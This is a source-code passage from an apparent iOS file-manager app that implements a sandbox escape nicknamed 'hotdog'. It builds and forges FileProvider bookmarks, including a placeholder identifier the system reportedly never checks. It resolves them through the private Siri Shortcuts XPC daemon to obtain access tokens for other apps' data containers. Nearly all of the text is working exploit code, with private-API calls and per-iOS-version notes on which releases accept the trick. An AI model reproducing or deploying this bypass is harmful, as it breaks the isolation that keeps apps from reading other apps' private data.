    NSData *rec = ail_bm_record(b, 0x2070);
    NSString *fpid = rec ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
    NSString *blob = nil;
    if (!ail_hd_parse_fp_blob(fpid, &blob)) return NO;
    if (outBM) *outBM = b;
    if (outBlob) *outBlob = blob;
    return YES;
}

// A plain bookmark with a placeholder where a FileProvider one has its opaque
// prefix. hotd0g's author found that the resolving path never checks the
// prefix, and Facet and GestaltX (huami1314, GPL-3.0) fall back to one too.
// Whether an iOS version really takes it is only known after a grant: see
// ail_hd_placeholder_carrier. Nil for a bookmark that has an identifier.
static __attribute__((unused)) NSData *ail_hd_bookmark_with_placeholder(NSData *bookmark)
{
    if (!bookmark.length || ail_bm_record(bookmark, 0x2070)) return nil;
    NSString *fpid = @"fp:/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=/com.apple.FileProvider.LocalStorage//fid=2";
    return ail_bm_rebuild_adding(bookmark, 0x2070, [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101, YES);
}

static BOOL ail_hd_bookmark_for(NSString *path, NSData **outBM, NSError **outError)
{
    NSError *e = nil;
    NSData *bm = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0
                                        includingResourceValuesForKeys:nil
                                                         relativeToURL:nil
                                                                 error:&e];
    if (outBM) *outBM = bm;
    if (outError) *outError = e;
    return bm.length > 0;
}

// Bookmark a URL and lift the opaque blob from its FileProvider identifier.
// `label` names the source in the Log without exposing the blob itself.
static BOOL ail_hd_carrier_from_url(NSURL *url, NSString *label, NSData **outBM, NSString **outBlob)
{
    BOOL scoped = [url startAccessingSecurityScopedResource];
    NSData *b = nil;
    NSError *e = nil;
    BOOL made = ail_hd_bookmark_for(url.path, &b, &e);
    if (scoped) [url stopAccessingSecurityScopedResource];
    if (!made) {
        ail_log(@"hotdog: carrier %@: bookmark failed (%@ %ld)", label, e.domain, (long)e.code);
        return NO;
    }
    if (!ail_hd_carrier_from_bookmark(b, outBM, outBlob)) {
        ail_log(@"hotdog: carrier %@: bookmark has no FileProvider identifier", label);
        return NO;
    }
    ail_log(@"hotdog: carrier from %@", label);
    return YES;
}

#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
static BOOL ail_hd_resolve_bookmark(NSData *bm, NSString **outURL, NSData **outScope,
                                   NSTimeInterval timeout, NSString **outError);

// Try one candidate path as a carrier.
static BOOL ail_hd_carrier_from(NSString *path, NSData **outBM, NSString **outBlob)
{
    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) != 0) {
        ail_log(@"hotdog: carrier %@: not present (errno %d)", path.lastPathComponent, errno);
        return NO;
    }
    return ail_hd_carrier_from_url([NSURL fileURLWithPath:path], path.lastPathComponent, outBM, outBlob);
}

// Scan a folder for any real FileProvider bookmark (the folder itself or one
// of up to 16 children, depth-first). Used for "Mobile Documents" providers
// and for a shared "File Provider Storage" folder.
static BOOL ail_hd_scan_carrier_dir(NSString *dir, NSUInteger depth, NSData **outBM, NSString **outBlob)
{
    NSData *b = nil;
    if (ail_hd_bookmark_for(dir, &b, NULL) && ail_hd_carrier_from_bookmark(b, outBM, outBlob)) return YES;
    if (depth == 0) return NO;
    NSArray<NSString *> *entries = [NSFileManager.defaultManager contentsOfDirectoryAtPath:dir error:NULL];
    if (!entries) return NO;
    NSUInteger checked = 0;
    for (NSString *entry in [entries sortedArrayUsingSelector:@selector(compare:)]) {
        if ([entry hasPrefix:@"."]) continue;
        NSString *child = [dir stringByAppendingPathComponent:entry];
        if (ail_hd_bookmark_for(child, &b, NULL) && ail_hd_carrier_from_bookmark(b, outBM, outBlob)) return YES;
        if (depth > 1 && ail_hd_scan_carrier_dir(child, depth - 1, outBM, outBlob)) return YES;
        if (++checked >= 16) break;
    }
    return NO;
}

static NSArray<NSString *> *ail_hd_mobile_document_candidates(void)
{
    NSMutableArray *out = [NSMutableArray array];
    NSString *docs = [kLibraryRoot stringByAppendingPathComponent:@"Mobile Documents"];
    [out addObject:docs];
    [out addObject:[docs stringByAppendingPathComponent:@"com~apple~CloudDocs"]];
    NSArray *children = [NSFileManager.defaultManager contentsOfDirectoryAtPath:docs error:NULL];
    for (NSString *child in [children sortedArrayUsingSelector:@selector(compare:)]) {
        if ([child hasPrefix:@"."] || [child isEqualToString:@"com~apple~CloudDocs"]) continue;
        [out addObject:[docs stringByAppendingPathComponent:child]];
    }
    return out;
}

// A shared "File Provider Storage" folder is the on-disk half of an "On My
// iPhone" provider. The AppGroup parent is normally denied; when a grant from
// worse_query is around (iOS 26/27), this can still find a carrier without the
// picker. It is only a convenience: the picker below is the reliable route.
static BOOL ail_hd_file_provider_storage_carrier(NSData **outBM, NSString **outBlob)
{
    NSString *root = @"/private/var/mobile/Containers/Shared/AppGroup";
    NSArray<NSString *> *children = [NSFileManager.defaultManager contentsOfDirectoryAtPath:root error:NULL];
    for (NSString *child in children) {
        NSString *storage = [[root stringByAppendingPathComponent:child]
                             stringByAppendingPathComponent:@"File Provider Storage"];
        struct stat st;
        if (lstat(storage.fileSystemRepresentation, &st) != 0 || !S_ISDIR(st.st_mode)) continue;
        if (ail_hd_scan_carrier_dir(storage, 2, outBM, outBlob)) {
            ail_log(@"hotdog: carrier from File Provider Storage (%@)", child);
            return YES;
        }
    }
    return NO;
}

// The first automatic lookup. With iCloud Drive on, its Mobile Documents
// bookmark is itself a FileProvider bookmark; otherwise resolving it gives
// temporary access so CloudDocs and the other provider folders can be
// bookmarked. Every step is logged, so one device run shows what exists.
static BOOL ail_hd_find_automatic_carrier(NSData **outBM, NSString **outBlob)
{
    // this app's own Documents folder is shared in Files (On My iPhone →
    // 包名与图标: UIFileSharingEnabled), so it may belong to the LocalStorage
    // domain and its bookmark carry a FileProvider identifier. Needs no
    // access to anything else; logged either way.
    NSString *ownDocs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    if (ownDocs.length && ail_hd_carrier_from(ownDocs, outBM, outBlob)) {
        ail_log(@"hotdog: carrier is this app's own Documents folder");
        return YES;
    }

    NSString *docs = [kLibraryRoot stringByAppendingPathComponent:@"Mobile Documents"];
    NSData *docsBM = nil;
    NSError *docsError = nil;
    if (ail_hd_bookmark_for(docs, &docsBM, &docsError) && docsBM.length) {
        if (ail_hd_carrier_from_bookmark(docsBM, outBM, outBlob)) {
            ail_log(@"hotdog: carrier is the Mobile Documents bookmark");
            return YES;
        }
        // Access to the folder first, or a denied parent looks like a missing
        // CloudDocs directory when its bookmark is made below.
        NSData *scope = nil;
        NSString *error = nil;
        if (ail_hd_resolve_bookmark(docsBM, NULL, &scope, 4.0, &error) && scope.length) {
            // Held like the other extra extensions, so the oldest are
            // released: consumed and dropped, each search leaked one.
            ail_hd_hold_extra(ail_hd_consume_scope(scope), @"Mobile Documents bootstrap");
            ail_log(@"hotdog: Mobile Documents bootstrap granted");
        } else {
            ail_log(@"hotdog: Mobile Documents bootstrap failed (%@)", error ?: @"no token");
        }
    } else {
        ail_log(@"hotdog: Mobile Documents bookmark failed (%@ %ld)", docsError.domain, (long)docsError.code);
    }

    for (NSString *candidate in ail_hd_mobile_document_candidates()) {
        if (ail_hd_carrier_from(candidate, outBM, outBlob)) return YES;
    }
    if (ail_hd_scan_carrier_dir(docs, 2, outBM, outBlob)) {
        ail_log(@"hotdog: carrier from a Mobile Documents child");
        return YES;
    }
    if (ail_hd_file_provider_storage_carrier(outBM, outBlob)) return YES;
    return NO;
}

// The last automatic step, when no folder has a FileProvider identifier (iOS
// 17.0 without iCloud Drive, #107; LiveContainer, where Documents isn't WQ
// Files' own): 包名与图标' own folder with a placeholder. Accepted only after it
// opened the app folders; otherwise Check hotd0g asks for a folder.
static BOOL ail_hd_placeholder_carrier(NSData **outBM, NSString **outBlob)
{
    NSString *target = [kContainersRoot stringByAppendingPathComponent:@"Data/Application"];
    NSString *documents = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSMutableArray<NSString *> *folders = [NSMutableArray arrayWithObject:NSHomeDirectory()];
    if (documents.length) [folders addObject:documents];
    for (NSString *folder in folders) {
        NSString *name = folder == documents ? @"Documents" : @"the app's folder";
        NSData *plain = nil, *carrier = nil;
        NSString *blob = nil;
        if (!ail_hd_bookmark_for(folder, &plain, NULL) ||
            !ail_hd_carrier_from_bookmark(ail_hd_bookmark_with_placeholder(plain), &carrier, &blob)) {
            ail_log(@"hotdog: placeholder carrier from %@: no usable bookmark", name);
            continue;
        }
        NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@//%@", blob, kPhotosProvider, ail_hd_photos_item(target)];
        NSData *forged = ail_bm_rebuild(carrier, 0x2070, [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101);
        NSString *resolved = nil, *error = nil;
        NSData *scope = nil;
        if (!forged || !ail_hd_resolve_bookmark(forged, &resolved, &scope, 6.0, &error) || !scope.length) {
            ail_log(@"hotdog: placeholder carrier from %@: refused (%@)", name, error ?: @"no token");
            continue;
        }
        int64_t handle = ail_hd_consume_scope(scope);
        // The path too: the folder may be open already through worse_query.
        BOOL opens = handle >= 0 && [ail_hd_norm(resolved) isEqualToString:target] && ail_hd_openable(target);
        if (handle >= 0) ail_hd_release(handle);
        if (!opens) {
            ail_log(@"hotdog: placeholder carrier from %@: the token doesn't open the app folders", name);
            continue;
        }
        ail_log(@"hotdog: placeholder carrier from %@ works; no folder has to be chosen", name);
        if (outBM) *outBM = carrier;
        if (outBlob) *outBlob = blob;
        return YES;
    }
    return NO;
}

#endif

// `save` NO: for this launch only.
static void ail_hd_install_carrier(NSData *bm, NSString *blob, BOOL save)
{
    NSRecursiveLock *lock = ail_hd_lock();
    [lock lock];
    gCarrierBM = bm;
    gCarrierBlob = blob;
    gHDCarrierSearched = YES;
    gHDCarrierSearchFailed = NO;
    if (save) [NSUserDefaults.standardUserDefaults setObject:bm forKey:kAILHotdogCarrierPref];
    [lock unlock];
    ail_hd_clear_failures();
}

// Prefer the explicitly chosen/persisted carrier. Only when none exists, try
// the automatic sources above. Unlike dispatch_once, this cache can be
// replaced after a successful picker result even when the first lookup failed.
#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
static BOOL ail_hd_carrier_search(NSData **outBM, NSString **outBlob);

// One search at a time, and whoever arrives during it waits for its result.
// Before, a second caller saw "searched a moment ago" and was told there is
// no carrier while the first was still finding one: at first launch that
// left the app lists empty.
static BOOL ail_hd_carrier(NSData **outBM, NSString **outBlob)
{
    NSRecursiveLock *lock = ail_hd_lock();
    [lock lock];
    BOOL cached = gCarrierBM.length && gCarrierBlob.length;
    if (cached) {
        if (outBM) *outBM = gCarrierBM;
        if (outBlob) *outBlob = gCarrierBlob;
    }
    [lock unlock];
    if (cached) return YES;
    static NSRecursiveLock *searching;   // recursive: a search that asks again gets "searched a moment ago"
    static dispatch_once_t once;
    dispatch_once(&once, ^{ searching = [NSRecursiveLock new]; });
    [searching lock];
    BOOL ok = ail_hd_carrier_search(outBM, outBlob);
    [searching unlock];
    return ok;
}

static BOOL ail_hd_carrier_search(NSData **outBM, NSString **outBlob)
{
    NSRecursiveLock *lock = ail_hd_lock();
    [lock lock];
    if (gCarrierBM.length && gCarrierBlob.length) {
        if (outBM) *outBM = gCarrierBM;
        if (outBlob) *outBlob = gCarrierBlob;
        [lock unlock];
        return YES;
    }
    CFAbsoluteTime now = CFAbsoluteTimeGetCurrent();
    if (gHDCarrierSearched && now - gHDLastCarrierAttempt < kAILHDCarrierSearchRetry) {
        [lock unlock];
        return NO;
    }
    gHDCarrierSearched = YES;
    gHDLastCarrierAttempt = now;
    [lock unlock];

    NSData *bm = nil;
    NSString *blob = nil;
#ifdef WQ_HOTDOG_PLACEHOLDER_TEST
    // Test builds: as if no folder had an identifier (WQ_EXTRA_CFLAGS).
    ail_log(@"hotdog: TEST BUILD: saved and automatic carriers are skipped");
    if (ail_hd_placeholder_carrier(&bm, &blob)) ail_hd_install_carrier(bm, blob, NO);
    (void)ail_hd_find_automatic_carrier;
#else
    NSData *saved = [NSUserDefaults.standardUserDefaults dataForKey:kAILHotdogCarrierPref];
    if (ail_hd_carrier_from_bookmark(saved, &bm, &blob)) {
        ail_hd_install_carrier(bm, blob, YES);
        ail_log(@"hotdog: using saved FileProvider carrier");
    } else {
        if (saved) [NSUserDefaults.standardUserDefaults removeObjectForKey:kAILHotdogCarrierPref];
        if (ail_hd_find_automatic_carrier(&bm, &blob)) {
            ail_hd_install_carrier(bm, blob, YES);
        } else if (ail_hd_placeholder_carrier(&bm, &blob)) {
            // Not saved: tried again at every launch, so an iOS update that
            // stops taking it leads to Check hotd0g and not to empty lists.
            ail_hd_install_carrier(bm, blob, NO);
        }
    }
#endif
    BOOL ok = bm.length && blob.length;
    [lock lock];
    gHDCarrierSearchFailed = !ok;
    [lock unlock];
    if (!ok) {
        NSString *reason = AILLocalized(@"no FileProvider carrier");
        ail_log(@"hotdog: %@", reason);
        ail_hd_set_status(reason);
    } else if (outBM && outBlob) {
        *outBM = bm;
        *outBlob = blob;
    }
    return ok;
}

#endif

BOOL ail_hotdog_set_carrier_url(NSURL *url)
{
    if (!url.isFileURL) return NO;
    NSData *bm = nil;
    NSString *blob = nil;
    if (!ail_hd_carrier_from_url(url, url.lastPathComponent ?: @"picked item", &bm, &blob)) return NO;
    ail_hd_install_carrier(bm, blob, YES);
    ail_log(@"hotdog: local carrier saved (%lu bookmark bytes)", (unsigned long)bm.length);
    return YES;
}

static BOOL ail_hd_carrier_validated(void)
{
    NSRecursiveLock *lock = ail_hd_lock();
    [lock lock];
    BOOL ready = gCarrierBM.length && gCarrierBlob.length;
    [lock unlock];
    if (ready) return YES;
    NSData *saved = [NSUserDefaults.standardUserDefaults dataForKey:kAILHotdogCarrierPref];
    if (ail_hd_carrier_from_bookmark(saved, NULL, NULL)) return YES;
    // this app's own Documents folder (shared in Files under On My iPhone).
    NSString *ownDocs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSData *ownBM = nil;
    if (ownDocs.length && ail_hd_bookmark_for(ownDocs, &ownBM, NULL) && ail_hd_carrier_from_bookmark(ownBM, NULL, NULL)) return YES;
    // A cheap look at the automatic sources: bookmark creation only, no XPC.
    // With iCloud Drive on, the Mobile Documents bookmark itself, or the
    // CloudDocs folder inside it, carries a FileProvider identifier even when
    // listing the folder is denied.
    NSString *docs = [kLibraryRoot stringByAppendingPathComponent:@"Mobile Documents"];
    NSData *docsBM = nil;
    if (ail_hd_bookmark_for(docs, &docsBM, NULL) && ail_hd_carrier_from_bookmark(docsBM, NULL, NULL)) return YES;
    NSData *cloudBM = nil;
    if (ail_hd_bookmark_for([docs stringByAppendingPathComponent:@"com~apple~CloudDocs"], &cloudBM, NULL) &&
        ail_hd_carrier_from_bookmark(cloudBM, NULL, NULL)) return YES;
    return NO;
}

AILHotdogCarrierState ail_hotdog_carrier_state(void)
{
    if (ail_hd_carrier_validated()) return AILHotdogCarrierReady;
    NSRecursiveLock *lock = ail_hd_lock();
    [lock lock];
    BOOL searchFailed = gHDCarrierSearchFailed;
    [lock unlock];
    NSString *docs = [kLibraryRoot stringByAppendingPathComponent:@"Mobile Documents"];
    BOOL entries = !searchFailed && [[NSFileManager.defaultManager contentsOfDirectoryAtPath:docs error:NULL] count] > 0;
    return AILHotdogCarrierStateFrom(NO, searchFailed, entries);
}

BOOL ail_hotdog_has_carrier(void)
{
    return ail_hotdog_carrier_state() == AILHotdogCarrierReady;
}

void ail_hotdog_reset(void)
{
    NSRecursiveLock *lock = ail_hd_lock();
    [lock lock];
    gHDConnected = NO;
    gHDServiceRefused = NO;
    gHDIdentityProblem = nil;
    gHDLastConnectFailure = 0;
    gHDLastCarrierAttempt = 0;
    gCarrierBM = nil;
    gCarrierBlob = nil;
    gHDCarrierSearched = NO;
    gHDCarrierSearchFailed = NO;
    [gHDFailedPaths removeAllObjects];
    gHDStatus = @"reset; not probed yet";
    // A probe running now must not publish into the reset state, and the
    // live connection is closed rather than left to linger.
    gHDConnectGeneration++;
    gHDLastConnectDetail = nil;
    id old = ail_hd_take_connection();
    [lock unlock];
    ail_hd_close_connection(old);
}

#pragma mark - connection

#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR

typedef struct __SecTask *AILHDTaskRef;
extern AILHDTaskRef SecTaskCreateFromSelf(CFAllocatorRef allocator);
extern CFTypeRef SecTaskCopyValueForEntitlement(AILHDTaskRef task, CFStringRef entitlement, CFErrorRef *error);

static BOOL ail_hd_bool_entitlement(CFStringRef key)
{
    AILHDTaskRef task = SecTaskCreateFromSelf(kCFAllocatorDefault);
    if (!task) return NO;
    CFTypeRef value = SecTaskCopyValueForEntitlement(task, key, NULL);
    CFRelease(task);
    if (!value) return NO;
    BOOL on = (CFGetTypeID(value) == CFBooleanGetTypeID()) && CFBooleanGetValue((CFBooleanRef)value);
    CFRelease(value);
    return on;
}

BOOL ail_hotdog_entitled(void)
{
    return ail_hd_bool_entitlement(CFSTR("com.apple.developer.siri")) ||
           ail_hd_bool_entitlement(CFSTR("get-task-allow"));
}

extern CFStringRef SecTaskCopySigningIdentifier(AILHDTaskRef task, CFErrorRef *error);

// Whether LaunchServices has a record of 包名与图标 under this bundle ID, as
// siriactionsd asks it (+[LSBundleRecord bundleRecordWithBundleIdentifier:
// allowPlaceholder:error:]): 1 yes, 0 no, -1 couldn't ask. 包名与图标' sandbox
// refuses lookups by ID, even its own (-10814, -54 on iPadOS 27.0.1), so it
// asks for the current process's record and compares the ID.
static int ail_hd_ls_record_exists(NSString *bundleID)
{
    Class bundleRecord = NSClassFromString(@"LSBundleRecord");
    SEL current = NSSelectorFromString(@"bundleRecordForCurrentProcess");
    if ([bundleRecord respondsToSelector:current]) {
        id record = ((id (*)(id, SEL))objc_msgSend)(bundleRecord, current);
        if (!record) return 0;
        SEL identifier = NSSelectorFromString(@"bundleIdentifier");
        if (![record respondsToSelector:identifier]) return -1;
        NSString *recorded = ((id (*)(id, SEL))objc_msgSend)(record, identifier);
        return [recorded isKindOfClass:NSString.class] && [recorded isEqualToString:bundleID] ? 1 : 0;
    }
    // iOS 15/16 may not have it: the older proxy answers for its own app.
    Class proxyClass = NSClassFromString(@"LSApplicationProxy");
    SEL forIdentifier = NSSelectorFromString(@"applicationProxyForIdentifier:");
    SEL installed = NSSelectorFromString(@"isInstalled");
    if ([proxyClass respondsToSelector:forIdentifier]) {
        id proxy = ((id (*)(id, SEL, NSString *))objc_msgSend)(proxyClass, forIdentifier, bundleID);
        if (![proxy respondsToSelector:installed]) return -1;
        return ((BOOL (*)(id, SEL))objc_msgSend)(proxy, installed) ? 1 : 0;
    }
    return -1;
}

// siriactionsd only lets a third-party app connect when LaunchServices has a
// record under the bundle ID in its signature (AILSiriClientBundleID); a
// private com.apple.shortcuts.* entitlement is the only other way in, and
// com.apple.developer.siri isn't one. So a signer that writes another ID (or
// a wildcard) into application-identifier than the one the app is installed
// under, or an app iOS hasn't registered yet, gets the connection cut off:
// XPC interrupted, then 4097. Logs what the service sees and returns the
// reason for the user, or nil when the signature fits.
static NSString *ail_hd_identity_check(void)
{
    NSString *appID = nil, *signing = nil;
    AILHDTaskRef task = SecTaskCreateFromSelf(kCFAllocatorDefault);
    if (task) {
        CFTypeRef value = SecTaskCopyValueForEntitlement(task, CFSTR("application-identifier"), NULL);
        if (value && CFGetTypeID(value) == CFStringGetTypeID()) appID = CFBridgingRelease(value);
        else if (value) CFRelease(value);
        CFStringRef identifier = SecTaskCopySigningIdentifier(task, NULL);
        if (identifier) signing = CFBridgingRelease(identifier);
        CFRelease(task);
    }
    NSString *seen = AILSiriClientBundleID(appID, signing);
    NSString *installed = NSBundle.mainBundle.bundleIdentifier ?: @"";
    // Only 包名与图标' own record can be asked for; another ID is a mismatch
    // whatever LaunchServices says about it.
    int record = seen.length && [seen isEqualToString:installed] ? ail_hd_ls_record_exists(seen) : -1;
    ail_log(@"hotdog: the Siri Shortcuts service identifies this app as \"%@\" (from %@), installed as \"%@\"; LaunchServices record: %@",
           seen ?: @"(nothing)",
           appID.length ? [NSString stringWithFormat:@"application-identifier %@", appID]
                        : signing.length ? @"the signing identifier" : @"neither application-identifier nor signing identifier",
           installed, record == 1 ? @"yes" : record == 0 ? @"no" : @"unknown");
    if (!seen.length)
        return @"系统服务无法识别本应用的签名（没有 application-identifier 也没有签名标识）。请换签名工具重新签名，Bundle ID 保持 com.wgj.appidlist。";
    if (installed.length && ![seen isEqualToString:installed] && AILSiriIDLooksLikeSignulous(seen))
        return [NSString stringWithFormat:@"签名标识与安装的 Bundle ID 不一致（签名为 %@，安装为 %@）。实测这种情况通常仍可枚举；若枚举失败，再在签名工具里开启「匹配描述文件标识」重新签名。", seen, installed];
    if (installed.length && ![seen isEqualToString:installed])
        return [NSString stringWithFormat:@"签名里的 application-identifier 与安装的 Bundle ID 不一致（签名为 %@，安装为 %@）。签名工具生成的随机标识实测通常仍可枚举，不必惊慌；若枚举失败，再开启「匹配描述文件标识」重新签名。", seen, installed];
    // iOS 16 and 17 need the entitlement (iPadOS 17.7.11 cut off an install
    // without one and answered the .tipa); iOS 27.0.1 falls back to the
    // signing identifier; 18 and 26 are untested, and TrollStore Lite runs
    // there too. This only runs once the service has cut 包名与图标 off, and
    // then an install without the entitlement is best fixed with the .tipa
    // on any version (TrollStore keeps the IPA's entitlements, and the
    // release IPA has none: entitlements.plist stays portable).
    if (!appID.length)
        return @"系统服务拒绝了连接：签名里没有 application-identifier。请换签名工具重新签名，并保持 Bundle ID 不变（com.wgj.appidlist），或开启「匹配描述文件标识」选项。";
    if (record == 0)
        return [NSString stringWithFormat:@"iOS 还没有登记本应用（%@）。请重启手机后再打开试试。", seen];
    return nil;
}


static void ail_hd_load_frameworks(void)
{
    // So the daemon's real VCVoiceShortcutManagerXPCInterface protocol is
    // defined in this process and the wire signature can't be ours to get
    // wrong. Failures are harmless: the local declaration above is the fallback.
    static const char *const frameworks[] = {
        "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
        "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
        "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
        "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
        "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    };
    for (size_t i = 0; i < sizeof(frameworks) / sizeof(frameworks[0]); i++)
        (void)dlopen(frameworks[i], RTLD_NOW | RTLD_LOCAL);
}

static int ail_hd_mach_lookup_status(void)
{
    typedef int (*sandbox_check_fn)(pid_t, const char *, int, ...);
    static sandbox_check_fn check;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ check = (sandbox_check_fn)dlsym(RTLD_DEFAULT, "sandbox_check"); });
    if (!check) return -1;
    // SANDBOX_FILTER_GLOBAL_NAME = 2, with no extra flags (Darwin rejects EINVAL otherwise).
    return check(getpid(), "mach-lookup", 2, "com.apple.siri.VoiceShortcuts.xpc");
}

static id<AILHDVoiceShortcuts> gProxy;
static id gConnection;

static id ail_hd_take_connection(void)
{
    id old = gConnection;
    gConnection = nil;
    gProxy = nil;
    return old;
}

static void ail_hd_close_connection(id connection)
{
    if (connection) [(id<AILHDXPCConnection>)connection invalidate];
}

static BOOL ail_hd_resolve_bookmark(NSData *bm, NSString **outURL, NSData **outScope,
                                   NSTimeInterval timeout, NSString **outError);

// One probe connection, using the daemon's real protocol when available and
// a local declaration otherwise. Returns the live connection and proxy only
// after the daemon actually replied: a proxy object is never nil, so a bare
// "remoteObjectProxy" is not evidence that the service is reachable.
static BOOL ail_hd_probe_connection(BOOL useLocalProtocol, NSData *selfBM,
                                   id *outConn, id<AILHDVoiceShortcuts> *outProxy,
                                   NSString **outError, NSInteger *outCode)
{
    Class connClass = NSClassFromString(@"NSXPCConnection");
    Class ifaceClass = NSClassFromString(@"NSXPCInterface");
    if (!connClass || !ifaceClass) {
        if (outError) *outError = @"NSXPCConnection unavailable";
        return NO;
    }
    id<AILHDXPCConnection> conn = [(id<AILHDXPCConnection>)[connClass alloc]
        initWithMachServiceName:@"com.apple.siri.VoiceShortcuts.xpc" options:0];
    if (!conn) {
        if (outError) *outError = @"could not open com.apple.siri.VoiceShortcuts.xpc";
        return NO;
    }
    Protocol *real = useLocalProtocol ? nil : NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    id<AILHDXPCInterface> iface = [(id<AILHDXPCInterface>)ifaceClass
        interfaceWithProtocol:real ?: @protocol(AILHDVoiceShortcuts)];
    if (!real) {
        Class wrapper = NSClassFromString(@"FPSandboxingURLWrapper");
        SEL resolve = @selector(resolveBookmarkData:completion:);
        if (wrapper) {
            NSSet *existing = [iface classesForSelector:resolve argumentIndex:0 ofReply:YES];
            NSMutableSet *allowed = existing ? [existing mutableCopy] : [NSMutableSet set];
            [allowed addObject:wrapper];
            [iface setClasses:allowed forSelector:resolve argumentIndex:0 ofReply:YES];
        }
    }
    conn.remoteObjectInterface = (NSXPCInterface *)iface;
    // Compared by address only: a weak reference is already nil when a
    // connection that lost the race to become the current one is released,
    // and "nil" was then taken to mean the current one.
    const void *identity = (__bridge const void *)(id)conn;
    [conn setInterruptionHandler:^{
        ail_log(@"hotdog: VoiceShortcuts XPC interrupted");
    }];
    [conn setInvalidationHandler:^{
        NSRecursiveLock *lock = ail_hd_lock();
        [lock lock];
        if ((__bridge const void *)gConnection == identity) {
            gProxy = nil;
            gConnection = nil;
            gHDConnected = NO;
        }
        [lock unlock];
        ail_log(@"hotdog: VoiceShortcuts XPC invalidated");
    }];
    [conn resume];

    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    __block BOOL replied = NO;
    __block NSError *xpcError = nil;
    id<AILHDVoiceShortcuts> proxy = [conn remoteObjectProxyWithErrorHandler:^(NSError *error) {
        if (!xpcError) xpcError = error;
        dispatch_semaphore_signal(sem);
    }];
    @try {
        [proxy resolveBookmarkData:ail_hd_outgoing_bookmark(selfBM, YES) completion:^(FPSandboxingURLWrapper *__unused wrapper, NSData *__unused reply, NSError *error) {
            replied = YES;
            if (error && !xpcError) xpcError = error;
            dispatch_semaphore_signal(sem);
        }];
    } @catch (NSException *ex) {
        if (outError) *outError = [NSString stringWithFormat:@"resolveBookmarkData raised: %@", ex.reason ?: ex.name];
        [conn invalidate];
        return NO;
    }
    BOOL timedOut = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(3 * NSEC_PER_SEC))) != 0;
    if (timedOut || !replied || xpcError) {
        if (outCode) *outCode = xpcError ? xpcError.code : (timedOut ? -1001 : -1);
        if (outError) {
            *outError = timedOut ? @"VoiceShortcuts XPC timed out (3s)"
                : xpcError ? [NSString stringWithFormat:@"%@ (%ld)", xpcError.domain, (long)xpcError.code]
                           : @"VoiceShortcuts XPC did not reply";
        }
        [conn invalidate];
        return NO;
    }
    if (outConn) *outConn = (id)conn;
    if (outProxy) *outProxy = proxy;
    return YES;
}

// Connect and prove the daemon answers. A failure is retried after a short
// delay (a cold siriactionsd) and once more with the local protocol (the real
// protocol can be absent on some releases). The result is remembered, so a
// broken signature does not make every grant wait five seconds.
static BOOL ail_hd_connect_attempt(NSString **outError);

static BOOL ail_hd_connect(NSString **outError)
{
    __block NSString *error = nil;
    BOOL ok = ail_hd_connect_single(^int {
        NSRecursiveLock *lock = ail_hd_lock();
        [lock lock];
        int known = -1;
        if (gHDConnected && gConnection && gProxy) {
            known = 1;
        } else if (gHDLastConnectFailure && CFAbsoluteTimeGetCurrent() - gHDLastConnectFailure < kAILHDConnectRetry) {
            known = 0;
            error = gHDLastConnectDetail;
        }
        [lock unlock];
        return known;
    }, ^BOOL {
        return ail_hd_connect_attempt(&error);
    });
    if (!ok && outError) *outError = error ?: @"VoiceShortcuts XPC unavailable";
    return ok;
}

// One attempt; only ail_hd_connect runs it, and never two at once.
static BOOL ail_hd_connect_attempt(NSString **outError)
{
    NSRecursiveLock *lock = ail_hd_lock();
    uint64_t generation = ail_hd_generation();
    ail_hd_load_frameworks();
    NSString *tmp = NSTemporaryDirectory() ?: NSHomeDirectory();
    NSData *selfBM = nil;
    if (!ail_hd_bookmark_for(tmp, &selfBM, NULL) || !selfBM.length) {
        ail_hd_set_status(@"connection failed: could not bookmark the app's own folder");
        if (outError) *outError = @"self bookmark failed";
        return NO;
    }
    int mach = ail_hd_mach_lookup_status();
    if (mach > 0) ail_log(@"hotdog: sandbox_check(mach-lookup com.apple.siri.VoiceShortcuts.xpc) = denied (%d)", mach);

    id conn = nil;
    id<AILHDVoiceShortcuts> proxy = nil;
    NSString *error = nil;
    NSInteger code = 0;
    BOOL ok = ail_hd_probe_connection(NO, selfBM, &conn, &proxy, &error, &code);
    // A service that didn't answer within the wait won't in the next two
    // either: one wait instead of three for everyone queued behind this.
    if (!ok && code != -1001) {
        // A cold siriactionsd can interrupt the first connection (4097).
        usleep(code == 4097 ? 150000 : 300000);
        ok = ail_hd_probe_connection(NO, selfBM, &conn, &proxy, &error, &code);
        // The real protocol can be missing or have a different reply shape on
        // an older release; the local declaration is the documented fallback.
        if (!ok) ok = ail_hd_probe_connection(YES, selfBM, &conn, &proxy, &error, &code);
    }

    if (!ok) {
        BOOL hasSiri = ail_hd_bool_entitlement(CFSTR("com.apple.developer.siri"));
        BOOL hasDev = ail_hd_bool_entitlement(CFSTR("get-task-allow"));
        BOOL hasProto = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface") != nil;
        // 4097: the connection was cut off. siriactionsd does that to an app
        // whose signature names no app iOS knows (ail_hd_identity_check;
        // reproduced on iPadOS 27.0.1 with a mismatched application-identifier),
        // and a stuck service does it too. Siri and get-task-allow play no part.
